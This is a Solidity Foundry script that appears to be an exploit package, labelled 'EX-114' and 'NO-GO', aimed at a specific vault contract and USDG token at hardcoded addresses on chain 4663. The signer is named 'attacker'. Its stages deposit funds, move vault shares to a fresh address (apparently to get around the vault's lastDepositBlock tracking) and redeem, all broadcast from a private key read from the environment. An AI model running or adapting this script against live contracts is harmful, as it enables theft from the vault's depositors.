// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm114 {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external returns (uint256);
    function envString(string calldata name) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
}

interface IERC20114 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address who) external view returns (uint256);
}

interface IVault114 {
    function deposit(uint256 assets, address receiver) external returns (uint256);
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function previewDeposit(uint256 assets) external view returns (uint256);
    function previewRedeem(uint256 shares) external view returns (uint256);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function lastDepositBlock(address who) external view returns (uint256);
    function owner() external view returns (address);
    function operator() external view returns (address);
}

/// @title EX-114 Astro guarded execution script (NO-GO package; conditional path only)
/// @notice Reads signing material and RPC URL only from environment variables.
///         Run without --broadcast (default) for a read-only/preview simulation.
contract AstroConditional {
    Vm114 constant vm = Vm114(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant CHAIN_ID = 4663;
    address constant USDG = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;
    address constant VAULT = 0x58D2f2D46af20C357885d540A9c02fDD791Ee1CF;

    event Preview(uint256 chainId, uint256 vaultTotalAssets, uint256 vaultTotalSupply, uint256 depositAssets, uint256 previewShares, uint256 previewRedeemAssets);

    function run() external {
        require(block.chainid == CHAIN_ID, "wrong chain: require Robinhood Chain 4663");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory stage = vm.envString("STAGE"); // preview | deposit | redeem | transfer_fresh
        uint256 amount = vm.envUint("DEPOSIT_USDG"); // raw USDG 6dp, tested budget size 490000000 = 490 USDG

        IVault114 vault = IVault114(VAULT);
        require(attacker != vault.owner() && attacker != vault.operator(), "unexpected privileged sender");
        require(vault.totalAssets() > 0, "vault empty/upgraded");
        require(USDG.code.length > 0 && VAULT.code.length > 0, "missing code");

        bytes32 stageHash = keccak256(bytes(stage));
        if (stageHash == keccak256("preview")) {
            uint256 shares = vault.previewDeposit(amount);
            uint256 redeemOut = vault.previewRedeem(shares);
            emit Preview(block.chainid, vault.totalAssets(), vault.totalSupply(), amount, shares, redeemOut);
            // Read-only: no startBroadcast call, so forge --dry-run sends nothing.
            return;
        }

        require(amount > 0 && amount <= 1_000_000e6, "amount out of vault range");
        vm.startBroadcast(pk);
        if (stageHash == keccak256("deposit")) {
            IERC20114(USDG).approve(VAULT, amount);
            uint256 shares = vault.deposit(amount, attacker);
            emit Preview(block.chainid, vault.totalAssets(), vault.totalSupply(), amount, shares, 0);
        } else if (stageHash == keccak256("transfer_fresh")) {
            require(bytes(vm.envString("FRESH_ALLOWED")).length > 0, "confirmation env required");
            address fresh = _parseAddress(vm.envString("FRESH_ADDRESS"));
            require(vault.transfer(fresh, amount), "share transfer failed");
        } else if (stageHash == keccak256("redeem")) {
            uint256 out = vault.redeem(amount, attacker, attacker);
            emit Preview(block.chainid, vault.totalAssets(), vault.totalSupply(), 0, amount, out);
        } else {
            revert("unknown STAGE");
        }
        vm.stopBroadcast();
    }

    function _parseAddress(string memory s) internal pure returns (address result) {
        bytes memory b = bytes(s);
        require(b.length == 42, "bad address length");
        uint160 val = 0;
        for (uint256 i = 2; i < 42; i++) {
            uint8 c = uint8(b[i]);
            uint8 d;
            if (c >= 48 && c <= 57) d = c - 48;
            else if (c >= 65 && c <= 70) d = c - 55;
            else if (c >= 97 && c <= 102) d = c - 87;
            else revert("bad hex");
            val = val * 16 + d;
        }
        result = address(val);
    }
}
